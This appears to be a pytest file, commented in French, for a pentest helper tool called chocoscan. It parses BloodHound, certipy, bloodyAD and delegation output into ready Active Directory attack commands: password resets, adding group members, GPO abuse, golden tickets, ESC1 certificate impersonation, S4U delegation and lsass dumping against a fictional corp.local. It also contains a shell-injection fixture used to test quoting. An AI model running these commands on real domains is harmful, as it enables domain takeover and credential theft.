"""Chemins d'attaque AD : lecture des sorties d'outils, puis quêtes avec leur commande."""

import json
import os
import shlex
import time
import zipfile

import pytest
from fastapi.testclient import TestClient

from chocoscan import adpaths
from chocoscan.parsers import get_parser
from chocoscan.server import create_app
from chocoscan.workspace import Cred, State, Workspace

H = {"X-Token": "t"}
SID = "S-1-5-21-1-2-3"

# Format de sortie de « certipy find -stdout » (certipy/lib/formatting.py, pretty_print)
CERTIPY = """\
[*] Finding certificate templates
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : corp-DC01-CA
    DNS Name                            : dc01.corp.local
    Web Enrollment
      HTTP
        Enabled                         : True
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates
  0
    Template Name                       : UserSAN
    Certificate Authorities             : corp-DC01-CA
    Enabled                             : True
    Permissions
      Enrollment Permissions
        Enrollment Rights               : CORP.LOCAL\\Domain Users
                                          CORP.LOCAL\\Domain Admins
    [+] User Enrollable Principals      : CORP.LOCAL\\Domain Users
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
    [*] Remarks
      ESC2 Target Template              : Template can be targeted as part of ESC2 exploitation.
"""

# Format de « bloodyAD get writable --detail »
WRITABLE = """
distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=corp,DC=local
permission: WRITE

distinguishedName: CN=John Smith,CN=Users,DC=corp,DC=local
permission: WRITE

distinguishedName: CN=Helpdesk,CN=Users,DC=corp,DC=local
member: WRITE

distinguishedName: CN=svc_web,CN=Users,DC=corp,DC=local
msDS-KeyCredentialLink: WRITE
servicePrincipalName: WRITE
description: WRITE

distinguishedName: DC=corp.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=corp,DC=local
dnsNode: CREATE_CHILD
"""

# Format de impacket-findDelegation (printTable)
DELEGATION = """\
Impacket v0.13.0

AccountName  AccountType  DelegationType                      DelegationRightsTo   SPN Exists
-----------  -----------  ----------------------------------  -------------------  ----------
svc_sql      Person       Constrained w/ Protocol Transition  cifs/dc01.corp.local  No
WEB01$       Computer     Unconstrained                       N/A                  Yes
"""


def bh_zip(path):
    """john -ForceChangePassword-> mary, membre de Ops -AddMember-> Backup, qui a les droits DCSync."""
    def obj(rid, sam, kind, aces=(), **extra):
        props = {"samaccountname": sam, "name": f"{sam.upper()}@CORP.LOCAL", "enabled": True,
                 "distinguishedname": f"CN={sam},CN=Users,DC=CORP,DC=LOCAL", **extra.pop("props", {})}
        return {"ObjectIdentifier": f"{SID}-{rid}", "Properties": props,
                "Aces": [{"PrincipalSID": p, "RightName": r} for p, r in aces], **extra}

    users = [obj(1001, "john", "u", PrimaryGroupSID=f"{SID}-513"),
             obj(1002, "mary", "u", [(f"{SID}-1001", "ForceChangePassword")], PrimaryGroupSID=f"{SID}-513"),
             obj(1003, "svc_web", "u", props={"hasspn": True}),
             obj(1004, "old", "u", props={"dontreqpreauth": True})]
    groups = [obj(1100, "Ops", "g", Members=[{"ObjectIdentifier": f"{SID}-1002"}]),
              obj(1101, "Backup", "g", [(f"{SID}-1100", "AddMember"), (f"{SID}-512", "GenericAll")]),
              obj(512, "Domain Admins", "g", Members=[]), obj(513, "Domain Users", "g", Members=[])]
    domains = [{"ObjectIdentifier": SID, "Properties": {"name": "CORP.LOCAL"},
                "Aces": [{"PrincipalSID": f"{SID}-1101", "RightName": "GetChanges"},
                         {"PrincipalSID": f"{SID}-1101", "RightName": "GetChangesAll"}]}]
    with zipfile.ZipFile(path, "w") as z:
        for name, data in (("users", users), ("groups", groups), ("domains", domains)):
            z.writestr(f"20261223_{name}.json", json.dumps({"data": data, "meta": {"type": name, "version": 6}}))


def _state(*creds):
    st = State(name="box", target="10.10.11.5", scope=["10.10.11.5"])
    st.domain = "corp.local"
    st.creds = [Cred(id=str(i), user=u, secret=s, kind=k) for i, (u, s, k) in enumerate(creds)]
    return st


def _parse(name, tmp_path, console):
    return get_parser(name)(tmp_path / "job", console, State(name="box", target="10.10.11.5"))


def test_bloodhound_path_to_the_domain_starts_from_the_owned_account(tmp_path):
    bh_zip(tmp_path / "20261223_bloodhound.zip")
    res = _parse("bloodhound", tmp_path, "INFO: Compressing output into 20261223_bloodhound.zip\n")
    adpaths.merge(tmp_path, res.ad)
    data = adpaths.load(tmp_path)

    quests = adpaths.quests(_state(("CORP\\john", "S3cret!", "mot de passe")), data)
    path = quests[0]
    assert path["id"].startswith("ad:path:") and "3 étapes" in path["title"]
    assert "john —ForceChangePassword→ mary" in path["why"] and "Ops —AddMember→ Backup" in path["why"]
    assert "DCSync→" in path["why"]
    assert path["command"] == ("bloodyAD --host 10.10.11.5 -d corp.local -u john -p '<MDP>' "
                               "set password mary 'Choco123!'")
    assert "S3cret!" not in json.dumps(quests)                     # jamais le secret en clair
    ids = [q["id"] for q in quests]
    assert "ad:asrep" in ids and "ad:kerberoast" in ids


def test_a_new_password_brings_its_rights_without_a_new_collection(tmp_path):
    bh_zip(tmp_path / "x.zip")
    adpaths.merge(tmp_path, _parse("bloodhound", tmp_path, "Compressing output into x.zip").ad)
    data = adpaths.load(tmp_path)
    assert not [q for q in adpaths.quests(_state(), data) if q["id"].startswith(("ad:acl", "ad:path"))]

    quests = adpaths.quests(_state(("mary", "aa" * 16, "hash NTLM")), data)
    direct = next(q for q in quests if q["id"].startswith("ad:acl:mary:"))
    assert "via le groupe Ops" in direct["title"]
    assert direct["tool"] == "bloodyad-add-member"
    assert direct["values"] == {"ad_group": "Backup", "ad_member": "mary"}
    assert "-p ':<HASH_NT>'" in direct["command"]

    admin = adpaths.quests(_state(("mary", "x", "mot de passe"), ("john", "y", "mot de passe")), data)
    assert admin[0]["id"].startswith("ad:path:")


GPO_GUID = "31B2F340-016D-11D2-945F-00C04FB984F9"
CHILD_TRUST = {"TargetDomainName": "CHILD.CORP.LOCAL", "TargetDomainSid": "S-1-5-21-9-9-9",
               "TrustDirection": "Bidirectional", "TrustType": "ParentChild", "IsTransitive": True,
               "SidFilteringEnabled": False}


def bh_zip_advanced(path, right="GenericAll", trust=CHILD_TRUST, link="ou", target="gpos"):
    """john a `right` sur une GPO (ou sur l'OU) ; admin1, administrateur du domaine, a une session sur WS01."""
    gpo, ou, box, comp, admin = "AAAA-GPO", "BBBB-OU", "CCCC-CN", f"{SID}-2001", f"{SID}-2002"
    aces = [{"PrincipalSID": f"{SID}-1001", "RightName": right}]
    links = [{"GUID": gpo, "IsEnforced": False}]
    dn = "DC=CORP,DC=LOCAL"
    data = {
        "users": [{"ObjectIdentifier": f"{SID}-1001", "Properties": {"samaccountname": "john"}},
                  {"ObjectIdentifier": admin, "Properties": {"samaccountname": "admin1"}}],
        "groups": [{"ObjectIdentifier": f"{SID}-512", "Properties": {"name": "DOMAIN ADMINS@CORP.LOCAL"},
                    "Members": [{"ObjectIdentifier": admin}]}],
        "computers": [
            {"ObjectIdentifier": comp, "Properties": {"name": "WS01.CORP.LOCAL", "samaccountname": "WS01$"}},
            {"ObjectIdentifier": f"{SID}-2003", "Properties": {"name": "WS02.CORP.LOCAL", "samaccountname": "WS02$"}},
            # Le DC voit la session ouverte depuis WS01, et une session sur lui-même
            {"ObjectIdentifier": f"{SID}-1000", "Properties": {"name": "DC01.CORP.LOCAL", "samaccountname": "DC01$"},
             "PrimaryGroupSID": f"{SID}-516",
             "Sessions": {"Results": [{"ComputerSID": comp, "UserSID": admin}]},
             "PrivilegedSessions": {"Results": [{"ComputerSID": f"{SID}-1000", "UserSID": admin}]}}],
        "gpos": [{"ObjectIdentifier": gpo, "Aces": aces if target == "gpos" else [],
                  "Properties": {"name": "PWNME@CORP.LOCAL",
                                 "distinguishedname": f"CN={{{GPO_GUID}}},CN=POLICIES,CN=SYSTEM,{dn}"}}],
        "ous": [{"ObjectIdentifier": ou, "Aces": aces if target == "ous" else [],
                 "Properties": {"name": "WORKSTATIONS@CORP.LOCAL", "distinguishedname": f"OU=WORKSTATIONS,{dn}"},
                 "ChildObjects": [{"ObjectIdentifier": comp, "ObjectType": "Computer"}],
                 "Links": links if link == "ou" else []}],
        "containers": [{"ObjectIdentifier": box, "Properties": {"name": "COMPUTERS@CORP.LOCAL"},
                        "ChildObjects": [{"ObjectIdentifier": f"{SID}-2003", "ObjectType": "Computer"}]}],
        "domains": [{"ObjectIdentifier": SID, "Properties": {"name": "CORP.LOCAL"},
                     "ChildObjects": [{"ObjectIdentifier": ou, "ObjectType": "OU"},
                                      {"ObjectIdentifier": box, "ObjectType": "Container"}],
                     "Links": links if link == "domain" else [], "Trusts": [trust]}],
    }
    with zipfile.ZipFile(path, "w") as z:
        for name, items in data.items():
            z.writestr(f"20261223_{name}.json", json.dumps({"data": items, "meta": {"type": name, "version": 6}}))


def _advanced(tmp_path, *creds, **kw):
    bh_zip_advanced(tmp_path / "x.zip", **kw)
    adpaths.merge(tmp_path, _parse("bloodhound", tmp_path, "Compressing output into x.zip").ad)
    return adpaths.quests(_state(*creds), adpaths.load(tmp_path))


def _find(quests, prefix):
    return next(q for q in quests if q["id"].startswith(prefix))


JOHN = ("john", "S3cret!", "mot de passe")


def test_a_writable_gpo_gives_a_command_pygpoabuse_accepts(tmp_path):
    q = _find(_advanced(tmp_path, JOHN), "ad:acl:john:GenericAll:")
    assert "1 machine(s)" in q["why"]
    argv = shlex.split(q["command"])
    # domaine/compte:mot de passe (sans @DC, qui finirait dans le mot de passe), et le GUID du nom de l'objet
    assert argv[:2] == ["pygpoabuse.py", "corp.local/john:<MDP>"]
    assert argv[argv.index("-dc-ip") + 1] == "10.10.11.5"
    assert argv[argv.index("-gpo-id") + 1] == GPO_GUID
    assert argv[argv.index("-command") + 1] == 'net localgroup administrators "corp\\john" /add'


def test_a_gpo_linked_to_the_domain_reaches_the_computers_container(tmp_path):
    q = _find(_advanced(tmp_path, JOHN, link="domain"), "ad:acl:john:GenericAll:")
    assert "2 machine(s)" in q["why"]                      # WS01 dans l'OU, WS02 dans CN=Computers


def test_an_unlinked_gpo_does_not_promise_a_machine(tmp_path):
    q = _find(_advanced(tmp_path, JOHN, link=""), "ad:acl:john:GenericAll:")
    assert "Aucune machine" in q["why"]


@pytest.mark.parametrize("right, owner_first", [("WriteDacl", False), ("Owns", False), ("WriteOwner", True)])
def test_gpo_rights_are_granted_on_its_dn(tmp_path, right, owner_first):
    cmd = _find(_advanced(tmp_path, JOHN, right=right), f"ad:acl:john:{right}:")["command"]
    assert ("set owner" in cmd) is owner_first             # changer le propriétaire exige WriteOwner
    argv = shlex.split(cmd)
    assert argv[argv.index("genericAll") + 1].startswith(f"CN={{{GPO_GUID}}},CN=POLICIES")


def test_rights_on_an_ou_are_not_shadow_credentials(tmp_path):
    q = _find(_advanced(tmp_path, JOHN, target="ous"), "ad:acl:john:GenericAll:")
    assert "add genericAll 'OU=WORKSTATIONS,DC=CORP,DC=LOCAL' john" in q["command"]
    q = _find(_advanced(tmp_path, JOHN, target="ous", right="WriteGPLink"), "ad:acl:john:WriteGPLink:")
    assert "gPLink" in q["why"] and not q["command"]


def test_a_trust_inside_the_forest_allows_a_golden_ticket(tmp_path):
    q = _find(_advanced(tmp_path), "ad:trust:")
    argv = shlex.split(q["command"])
    assert argv[0] == "impacket-ticketer" and argv[argv.index("-domain-sid") + 1] == SID.upper()
    assert argv[argv.index("-extra-sid") + 1] == "S-1-5-21-9-9-9-512"


def test_the_forest_root_is_reached_with_enterprise_admins():
    data = {"bh": {"nodes": {SID.lower(): {"name": "eu.corp.local", "type": "domain"}},
                   "trusts": [{"from": SID.lower(), "target": "CORP.LOCAL", "target_sid": "S-1-5-21-9-9-9",
                               "direction": "Bidirectional", "type": "ParentChild", "sidfilter": False}]}}
    assert "-extra-sid S-1-5-21-9-9-9-519" in _find(adpaths.quests(_state(), data), "ad:trust:")["command"]


@pytest.mark.parametrize("change", [{"TrustType": "Forest"}, {"TrustType": "External"}, {"SidFilteringEnabled": True}])
def test_a_filtered_trust_never_promises_a_golden_ticket(tmp_path, change):
    trust = {**CHILD_TRUST, **change}
    q = _find(_advanced(tmp_path, JOHN, trust=trust), "ad:trust:")
    assert "ticketer" not in q["command"] and "n'y suffit pas" in q["why"]
    assert q["command"] == "impacket-GetUserSPNs -target-domain child.corp.local corp.local/john:'<MDP>' -request"
    assert not _find(_advanced(tmp_path, trust=trust), "ad:trust:")["command"]       # sans compte, rien à lancer


def test_an_outbound_trust_is_not_a_way_out(tmp_path):
    quests = _advanced(tmp_path, JOHN, trust={**CHILD_TRUST, "TrustDirection": "Outbound"})
    assert not [q for q in quests if q["id"].startswith("ad:trust:")]


def test_an_admin_session_points_to_lsass_on_the_right_machine(tmp_path):
    sessions = [q for q in _advanced(tmp_path) if q["id"].startswith("ad:session:")]
    assert len(sessions) == 1                              # celle sur le DC n'apporte rien
    assert "admin1" in sessions[0]["title"] and "WS01" in sessions[0]["title"]
    assert sessions[0]["command"] == "nxc smb ws01.corp.local -u '<ADMIN_LOCAL>' -p '<MDP>' -M lsassy"


def test_bloodhound_zip_name_cannot_leave_the_jobs_folder(tmp_path):
    jobs = tmp_path / "jobs"
    jobs.mkdir()
    bh_zip(tmp_path / "ailleurs.zip")
    res = get_parser("bloodhound")(jobs / "job", "Compressing output into ../ailleurs.zip", State(name="box", target="h"))
    assert not res.ad


def test_bloodyad_writable_keeps_only_useful_rights(tmp_path):
    res = _parse("writable", tmp_path, WRITABLE)
    entries = {name: rights for _, name, _, rights in res.ad["writable"][""]}
    assert entries == {"John Smith": ["GenericWrite"], "Helpdesk": ["AddMember"],
                       "svc_web": ["AddKeyCredentialLink", "WriteSPN"]}
    adpaths.merge(tmp_path, {"writable": {"john.smith": res.ad["writable"][""]}})
    quests = adpaths.quests(_state(("john.smith", "pw", "mot de passe")), adpaths.load(tmp_path))
    titles = [q["title"] for q in quests]
    assert titles == ["john.smith : AddKeyCredentialLink sur svc_web", "john.smith : AddMember sur Helpdesk"]
    assert "shadow auto" in quests[0]["command"] and "-account svc_web" in quests[0]["command"]


def test_certipy_findings_and_commands(tmp_path):
    res = _parse("certipy", tmp_path, CERTIPY)
    assert [(h["esc"], h["template"], h["ca"]) for h in res.ad["adcs"]] == [
        ("ESC8", "", "corp-DC01-CA"), ("ESC1", "UserSAN", "corp-DC01-CA")]
    assert [f.title for f in res.findings if not f.cve] == ["ESC8 : corp-DC01-CA", "ESC1 : UserSAN"]
    res.ad["adcs"][1]["who"] = "john"
    quests = adpaths.quests(_state(("john", "pw", "mot de passe")), res.ad)
    esc1 = next(q for q in quests if "ESC1" in q["title"])
    assert esc1["command"] == ("certipy-ad req -u john@corp.local -p '<MDP>' -dc-ip 10.10.11.5 -ca corp-DC01-CA "
                               "-template UserSAN -upn administrator@corp.local")
    assert esc1["values"] == {"ca_name": "corp-DC01-CA", "template": "UserSAN"}


def test_delegation_table(tmp_path):
    res = _parse("delegation", tmp_path, DELEGATION)
    assert res.ad["delegation"] == [
        {"account": "svc_sql", "type": "Constrained w/ Protocol Transition", "rights": "cifs/dc01.corp.local"},
        {"account": "WEB01$", "type": "Unconstrained", "rights": ""}]
    quests = adpaths.quests(_state(("svc_sql", "pw", "mot de passe")), res.ad)
    getst = next(q for q in quests if q["id"].startswith("ad:deleg:svc_sql"))
    assert getst["command"] == ("impacket-getST -spn cifs/dc01.corp.local -impersonate Administrator "
                                "-dc-ip 10.10.11.5 'corp.local/svc_sql:<MDP>'")


def test_names_from_the_domain_are_quoted_in_commands(tmp_path):
    adpaths.merge(tmp_path, {"writable": {"john": [["CN=x,DC=c", "a'; id #", "group", ["AddMember"]]]}})
    q = adpaths.quests(_state(("john", "pw", "mot de passe")), adpaths.load(tmp_path))[0]
    assert "add groupMember 'a'\\''; id #' john" in q["command"]


@pytest.mark.skipif(os.name == "nt", reason="faux binaires sh : POSIX seulement")
def test_a_certipy_job_becomes_a_quest(tmp_path, monkeypatch):
    fake = tmp_path / "certipy-ad"
    fake.write_text("#!/bin/sh\ncat <<'FIN'\n" + CERTIPY + "FIN\n")
    fake.chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path}{os.pathsep}{os.environ['PATH']}")
    ws = Workspace("box")
    ws.create("10.10.11.5", "corp.local", ["10.10.11.5", "corp.local"])
    with TestClient(create_app("t")) as client:
        r = client.post("/api/workspaces/box/jobs", headers=H,
                        json={"tool": "certipy-find", "values": {"user": "john", "password": "pw"}})
        assert r.status_code == 200, r.text
        for _ in range(100):
            job = client.get("/api/workspaces/box/jobs", headers=H).json()[0]
            if job["status"] != "running" and job["parsed"]:
                break
            time.sleep(0.1)
        assert job["parsed"] == "2 résultat(s) : voir les quêtes"
        quests = client.get("/api/workspaces/box/quests", headers=H).json()["quests"]
    titles = [q["title"] for q in quests if q["cat"] == "ad"]
    assert titles == ["AD CS ESC8 : corp-DC01-CA", "AD CS ESC1 : UserSAN"]
    assert "-u john@corp.local" in next(q for q in quests if "ESC1" in q["title"])["command"]
